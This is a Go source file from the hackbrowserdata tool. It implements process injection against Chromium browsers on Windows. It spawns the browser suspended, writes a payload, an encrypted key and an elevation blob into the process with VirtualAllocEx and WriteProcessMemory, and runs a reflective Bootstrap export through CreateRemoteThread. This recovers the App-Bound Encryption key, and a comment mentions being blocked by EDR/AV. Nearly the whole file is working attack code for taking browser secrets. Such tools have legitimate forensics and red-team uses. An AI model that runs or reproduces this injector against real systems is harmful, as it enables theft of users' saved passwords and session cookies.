//go:build windows

package injector

import (
	"bytes"
	"context"
	"debug/pe"
	"encoding/binary"
	"errors"
	"fmt"
	"runtime"
	"syscall"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"

	"github.com/moond4rk/hackbrowserdata/internal/abe/native/bootstrap"
	"github.com/moond4rk/hackbrowserdata/internal/winapi"
)

const (
	exportName = "Bootstrap"
	// 30s covers GoogleChromeElevationService cold-start on first call after boot.
	injectWait              = 30 * time.Second
	terminateWait           = 2 * time.Second
	waitPoll                = 100 * time.Millisecond
	bootstrapParamFieldSize = 8
	// stillActive is STILL_ACTIVE, the exit code GetExitCodeProcess reports for a process that is still running.
	stillActive uint32 = 259
)

// errBootstrapTimeout marks a WAIT_TIMEOUT so Inject reads the progress marker before the process is killed.
var errBootstrapTimeout = errors.New("injector: remote Bootstrap thread timed out")

// Request is what Inject needs to run the payload in one browser process.
type Request struct {
	ExecutablePath string
	Payload        []byte
	EncryptedKey   []byte
	Elevator       []byte
}

// Inject spawns request.ExecutablePath suspended, runs the payload's Bootstrap export in it, and returns its key.
func Inject(ctx context.Context, request Request) ([]byte, error) {
	if len(request.Payload) == 0 {
		return nil, errors.New("injector: empty payload")
	}
	if request.ExecutablePath == "" {
		return nil, errors.New("injector: empty executable path")
	}
	if len(request.EncryptedKey) == 0 {
		return nil, errors.New("injector: empty encrypted key")
	}
	if len(request.Elevator) == 0 {
		return nil, errors.New("injector: empty elevator")
	}
	if runtime.GOARCH != "amd64" {
		return nil, fmt.Errorf("injector: only amd64 is supported (got %s)", runtime.GOARCH)
	}
	if err := ctx.Err(); err != nil {
		return nil, fmt.Errorf("injector: %w", err)
	}

	loaderOffset, err := findLoaderOffset(request.Payload)
	if err != nil {
		return nil, err
	}

	job, err := createKillOnCloseJob()
	if err != nil {
		return nil, err
	}

	pi, err := spawnSuspended(request.ExecutablePath)
	if err != nil {
		closeJob(job)
		return nil, err
	}
	defer windows.CloseHandle(pi.Process)
	defer windows.CloseHandle(pi.Thread)

	if err := windows.AssignProcessToJobObject(job, pi.Process); err != nil {
		terminateProcess(pi.Process, 1)
		closeJob(job)
		return nil, fmt.Errorf("injector: assign process to job: %w", err)
	}
	defer stopJob(job, pi.Process)

	target, err := prepareTarget(pi.Process, request.Payload, request.EncryptedKey, request.Elevator)
	if err != nil {
		return nil, err
	}

	waitErr := runAndWait(ctx, pi.Process, target.payloadBase, loaderOffset, target.paramsBase)
	if waitErr != nil && !errors.Is(waitErr, errBootstrapTimeout) {
		return nil, waitErr
	}

	result, err := readOutcome(pi.Process, target.scratchBase, waitErr)
	if err != nil {
		return nil, err
	}
	return result.Key, nil
}

type targetLayout struct {
	payloadBase uintptr
	scratchBase uintptr
	paramsBase  uintptr
}

func prepareTarget(proc windows.Handle, payload, encryptedKey, elevator []byte) (targetLayout, error) {
	payloadBase, err := writeRemotePayload(proc, payload)
	if err != nil {
		return targetLayout{}, err
	}
	scratchBase, err := allocateScratch(proc)
	if err != nil {
		return targetLayout{}, err
	}
	encryptedKeyBase, err := writeRemoteData(proc, encryptedKey)
	if err != nil {
		return targetLayout{}, err
	}
	elevatorBase, err := writeRemoteData(proc, elevator)
	if err != nil {
		return targetLayout{}, err
	}
	paramsBase, err := writeBootstrapParams(proc, bootstrapAddresses{
		scratchBase:     scratchBase,
		payloadBase:     payloadBase,
		encryptedKey:    encryptedKeyBase,
		encryptedKeyLen: uintptr(len(encryptedKey)),
		elevator:        elevatorBase,
		elevatorLen:     uintptr(len(elevator)),
	})
	if err != nil {
		return targetLayout{}, err
	}
	return targetLayout{payloadBase: payloadBase, scratchBase: scratchBase, paramsBase: paramsBase}, nil
}

// readOutcome reads scratch while the target lives and turns wait, exit, and scratch failures into one error.
func readOutcome(proc windows.Handle, scratchBase uintptr, waitErr error) (scratchResult, error) {
	result, readErr := readScratch(proc, scratchBase)
	if readErr != nil {
		if exitCode, exited := processExitCode(proc); exited {
			return scratchResult{}, fmt.Errorf("injector: target process exited with code 0x%08x (scratch unreadable: %w)", exitCode, readErr)
		}
	}
	if waitErr != nil {
		if readErr != nil {
			return scratchResult{}, fmt.Errorf("%w (scratch unreadable: %w)", waitErr, readErr)
		}
		return scratchResult{}, fmt.Errorf("%w (%s)", waitErr, formatABEError(result))
	}
	if readErr != nil {
		return scratchResult{}, fmt.Errorf("injector: %w", readErr)
	}
	if result.Status != bootstrap.KeyStatusReady {
		return scratchResult{}, fmt.Errorf("injector: payload did not publish key (%s)", formatABEError(result))
	}
	return result, nil
}

func processExitCode(proc windows.Handle) (uint32, bool) {
	var exitCode uint32
	if err := windows.GetExitCodeProcess(proc, &exitCode); err != nil || exitCode == stillActive {
		return 0, false
	}
	return exitCode, true
}

type scratchResult struct {
	Marker       byte
	Status       byte
	ErrCode      byte
	HResult      uint32
	ComErr       uint32
	ActualKeyLen uint32
	Win32Err     uint32
	Key          []byte
}

func findLoaderOffset(payload []byte) (uint32, error) {
	file, err := pe.NewFile(bytes.NewReader(payload))
	if err != nil {
		return 0, fmt.Errorf("injector: parse payload: %w", err)
	}
	if file.Machine != pe.IMAGE_FILE_MACHINE_AMD64 {
		return 0, fmt.Errorf("injector: only amd64 payload is supported (got %#x)", file.Machine)
	}
	off, err := findExportFileOffset(file, exportName)
	if err != nil {
		return 0, fmt.Errorf("injector: locate %s: %w", exportName, err)
	}
	return off, nil
}

// spawnSuspended never resumes the browser's own thread, so only Bootstrap runs and no Chromium window appears.
func spawnSuspended(exePath string) (*windows.ProcessInformation, error) {
	exePtr, err := syscall.UTF16PtrFromString(exePath)
	if err != nil {
		return nil, fmt.Errorf("injector: exe path: %w", err)
	}
	si := &windows.StartupInfo{
		Cb: uint32(unsafe.Sizeof(windows.StartupInfo{})),
	}
	pi := &windows.ProcessInformation{}
	err = windows.CreateProcess(
		exePtr, nil, nil, nil,
		false,
		windows.CREATE_SUSPENDED,
		nil, nil, si, pi,
	)
	if err != nil {
		return nil, fmt.Errorf("injector: CreateProcess: %w", err)
	}
	return pi, nil
}

func createKillOnCloseJob() (windows.Handle, error) {
	job, err := windows.CreateJobObject(nil, nil)
	if err != nil {
		return 0, fmt.Errorf("injector: CreateJobObject: %w", err)
	}
	limits := windows.JOBOBJECT_EXTENDED_LIMIT_INFORMATION{
		BasicLimitInformation: windows.JOBOBJECT_BASIC_LIMIT_INFORMATION{
			LimitFlags: windows.JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE,
		},
	}
	if _, err := windows.SetInformationJobObject(job, windows.JobObjectExtendedLimitInformation,
		uintptr(unsafe.Pointer(&limits)), uint32(unsafe.Sizeof(limits))); err != nil {
		closeJob(job)
		return 0, fmt.Errorf("injector: SetInformationJobObject: %w", err)
	}
	return job, nil
}

// closeJob ignores close errors: closing the last job handle is the teardown that kills its processes.
func closeJob(job windows.Handle) {
	_ = windows.CloseHandle(job)
}

// stopJob closes the job to kill the browser, then waits so it is gone before Inject returns.
func stopJob(job, proc windows.Handle) {
	closeJob(job)
	// Waiting only bounds teardown; a wait error leaves the job already closed and the browser killed.
	_, _ = windows.WaitForSingleObject(proc, uint32(terminateWait/time.Millisecond))
}

func writeRemotePayload(proc windows.Handle, payload []byte) (uintptr, error) {
	remoteBase, err := winapi.VirtualAllocEx(proc,
		uintptr(len(payload)),
		uint32(windows.MEM_COMMIT|windows.MEM_RESERVE),
		uint32(windows.PAGE_READWRITE),
	)
	if err != nil {
		return 0, fmt.Errorf("injector: %w", err)
	}

	var written uintptr
	if err := windows.WriteProcessMemory(proc, remoteBase, &payload[0], uintptr(len(payload)), &written); err != nil {
		return 0, fmt.Errorf("injector: WriteProcessMemory: %w", err)
	}
	if int(written) != len(payload) {
		return 0, fmt.Errorf("injector: short write to target (%d/%d)", written, len(payload))
	}
	var oldProtect uint32
	if err := windows.VirtualProtectEx(proc, remoteBase, uintptr(len(payload)), uint32(windows.PAGE_EXECUTE_READ), &oldProtect); err != nil {
		return 0, fmt.Errorf("injector: protect payload: %w", err)
	}
	// Bootstrap flushes again after mapping its sections, too late to cover its own first instruction.
	if err := winapi.FlushInstructionCache(proc, remoteBase, uintptr(len(payload))); err != nil {
		return 0, fmt.Errorf("injector: flush instruction cache: %w", err)
	}
	return remoteBase, nil
}

func writeRemoteData(proc windows.Handle, data []byte) (uintptr, error) {
	if len(data) == 0 {
		return 0, errors.New("injector: empty remote data")
	}
	remoteBase, err := winapi.VirtualAllocEx(proc,
		uintptr(len(data)),
		uint32(windows.MEM_COMMIT|windows.MEM_RESERVE),
		uint32(windows.PAGE_READWRITE),
	)
	if err != nil {
		return 0, fmt.Errorf("injector: allocate data: %w", err)
	}
	var written uintptr
	if err := windows.WriteProcessMemory(proc, remoteBase, &data[0], uintptr(len(data)), &written); err != nil {
		return 0, fmt.Errorf("injector: write data: %w", err)
	}
	if int(written) != len(data) {
		return 0, fmt.Errorf("injector: short write to data (%d/%d)", written, len(data))
	}
	return remoteBase, nil
}

func allocateScratch(proc windows.Handle) (uintptr, error) {
	// Scratch gets its own RW block so the payload image can stay execute-only.
	remoteBase, err := winapi.VirtualAllocEx(proc,
		uintptr(bootstrap.ScratchSize),
		uint32(windows.MEM_COMMIT|windows.MEM_RESERVE),
		uint32(windows.PAGE_READWRITE),
	)
	if err != nil {
		return 0, fmt.Errorf("injector: allocate scratch: %w", err)
	}
	return remoteBase, nil
}

type bootstrapAddresses struct {
	scratchBase     uintptr
	payloadBase     uintptr
	encryptedKey    uintptr
	encryptedKeyLen uintptr
	elevator        uintptr
	elevatorLen     uintptr
}

type bootstrapParam struct {
	name   string
	offset int
	addr   uintptr
}

// encodeBootstrapParams uses the generated offsets, so a layout change shows as a layout.go diff, not a bad pointer.
func encodeBootstrapParams(addresses bootstrapAddresses) ([]byte, error) {
	values := []bootstrapParam{
		{"scratch_base", bootstrap.ParamScratchBase, addresses.scratchBase},
		{"payload_base", bootstrap.ParamPayloadBase, addresses.payloadBase},
		{"encrypted_key", bootstrap.ParamEncryptedKey, addresses.encryptedKey},
		{"encrypted_key_len", bootstrap.ParamEncryptedKeyLen, addresses.encryptedKeyLen},
		{"elevator", bootstrap.ParamElevator, addresses.elevator},
		{"elevator_len", bootstrap.ParamElevatorLen, addresses.elevatorLen},
	}
	procs := []bootstrapParam{
		{"LoadLibraryA", bootstrap.ParamLoadLibraryA, winapi.AddrLoadLibraryA()},
		{"GetProcAddress", bootstrap.ParamGetProcAddress, winapi.AddrGetProcAddress()},
		{"GetLastError", bootstrap.ParamGetLastError, winapi.AddrGetLastError()},
		{"VirtualAlloc", bootstrap.ParamVirtualAlloc, winapi.AddrVirtualAlloc()},
		{"VirtualProtect", bootstrap.ParamVirtualProtect, winapi.AddrVirtualProtect()},
		{"NtFlushInstructionCache", bootstrap.ParamNtFlushIC, winapi.AddrNtFlushInstructionCache()},
	}
	params := make([]byte, bootstrap.ParamsSize)
	for _, group := range [][]bootstrapParam{values, procs} {
		for _, f := range group {
			if f.addr == 0 {
				return nil, fmt.Errorf("injector: bootstrap param %s did not resolve", f.name)
			}
			if err := putBootstrapParam(params, f.offset, f.addr); err != nil {
				return nil, err
			}
		}
	}
	return params, nil
}

func putBootstrapParam(params []byte, offset int, addr uintptr) error {
	if offset < 0 || offset > len(params)-bootstrapParamFieldSize {
		return fmt.Errorf("injector: bootstrap param offset %d out of bounds for %d-byte block", offset, len(params))
	}
	binary.LittleEndian.PutUint64(params[offset:offset+bootstrapParamFieldSize], uint64(addr))
	return nil
}

func writeBootstrapParams(proc windows.Handle, addresses bootstrapAddresses) (uintptr, error) {
	params, err := encodeBootstrapParams(addresses)
	if err != nil {
		return 0, err
	}

	remoteBase, err := winapi.VirtualAllocEx(proc,
		uintptr(len(params)),
		uint32(windows.MEM_COMMIT|windows.MEM_RESERVE),
		uint32(windows.PAGE_READWRITE),
	)
	if err != nil {
		return 0, fmt.Errorf("injector: allocate bootstrap params: %w", err)
	}
	var written uintptr
	if err := windows.WriteProcessMemory(proc, remoteBase, &params[0], uintptr(len(params)), &written); err != nil {
		return 0, fmt.Errorf("injector: write bootstrap params: %w", err)
	}
	if int(written) != len(params) {
		return 0, fmt.Errorf("injector: short write to bootstrap params (%d/%d)", written, len(params))
	}
	return remoteBase, nil
}

func runAndWait(ctx context.Context, proc windows.Handle, payloadBase uintptr, loaderOffset uint32, paramsBase uintptr) error {
	if err := ctx.Err(); err != nil {
		return fmt.Errorf("injector: waiting for remote Bootstrap thread: %w", err)
	}
	entry := payloadBase + uintptr(loaderOffset)
	thread, err := winapi.CreateRemoteThread(proc, entry, paramsBase)
	if err != nil {
		// A dead target and an EDR-blocked live one need different fixes, so the error says which it was.
		var exitCode uint32
		if gecErr := windows.GetExitCodeProcess(proc, &exitCode); gecErr == nil {
			if exitCode == stillActive {
				return fmt.Errorf("injector: %w (target alive; likely EDR/AV blocking remote-thread injection)", err)
			}
			return fmt.Errorf("injector: %w (target exited with code 0x%x before injection)", err, exitCode)
		}
		return fmt.Errorf("injector: %w", err)
	}
	defer windows.CloseHandle(thread)

	deadline := time.Now().Add(injectWait)
	for {
		if err := ctx.Err(); err != nil {
			return fmt.Errorf("injector: waiting for remote Bootstrap thread: %w", err)
		}
		remaining := time.Until(deadline)
		if remaining <= 0 {
			return fmt.Errorf("%w after %s", errBootstrapTimeout, injectWait)
		}
		slice := waitPoll
		if remaining < slice {
			slice = remaining
		}
		waitMillis := uint32((slice + time.Millisecond - 1) / time.Millisecond)
		state, err := windows.WaitForSingleObject(thread, waitMillis)
		if err != nil {
			return fmt.Errorf("injector: WaitForSingleObject: %w", err)
		}
		switch state {
		case windows.WAIT_OBJECT_0:
			if err := ctx.Err(); err != nil {
				return fmt.Errorf("injector: waiting for remote Bootstrap thread: %w", err)
			}
			return nil
		case uint32(windows.WAIT_TIMEOUT):
			continue
		default:
			return fmt.Errorf("injector: remote Bootstrap thread wait returned 0x%x", state)
		}
	}
}

// terminateProcess ends a child that never joined the job; cleanup errors add nothing to the assign error.
func terminateProcess(proc windows.Handle, exitCode uint32) {
	_ = windows.TerminateProcess(proc, exitCode)
	_, _ = windows.WaitForSingleObject(proc, uint32(terminateWait/time.Millisecond))
}

// readScratch errs only when our own read fails; a failure the payload reports comes back in the result.
func readScratch(proc windows.Handle, scratchBase uintptr) (scratchResult, error) {
	buf := make([]byte, bootstrap.ScratchSize)
	var n uintptr
	if err := windows.ReadProcessMemory(proc, scratchBase, &buf[0], uintptr(len(buf)), &n); err != nil {
		return scratchResult{}, fmt.Errorf("read scratch: %w", err)
	}
	if int(n) != len(buf) {
		return scratchResult{}, fmt.Errorf("read scratch: short read %d/%d", n, len(buf))
	}
	result := scratchResult{
		Marker:       buf[bootstrap.MarkerOffset],
		Status:       buf[bootstrap.KeyStatusOffset],
		ErrCode:      buf[bootstrap.ExtractErrCodeOffset],
		HResult:      binary.LittleEndian.Uint32(buf[bootstrap.HResultOffset:]),
		ComErr:       binary.LittleEndian.Uint32(buf[bootstrap.ComErrOffset:]),
		ActualKeyLen: binary.LittleEndian.Uint32(buf[bootstrap.ActualKeyLenOffset:]),
		Win32Err:     binary.LittleEndian.Uint32(buf[bootstrap.Win32ErrOffset:]),
	}
	if result.Status == bootstrap.KeyStatusReady {
		key := make([]byte, bootstrap.KeyLen)
		copy(key, buf[bootstrap.KeyOffset:])
		result.Key = key
	}
	return result, nil
}
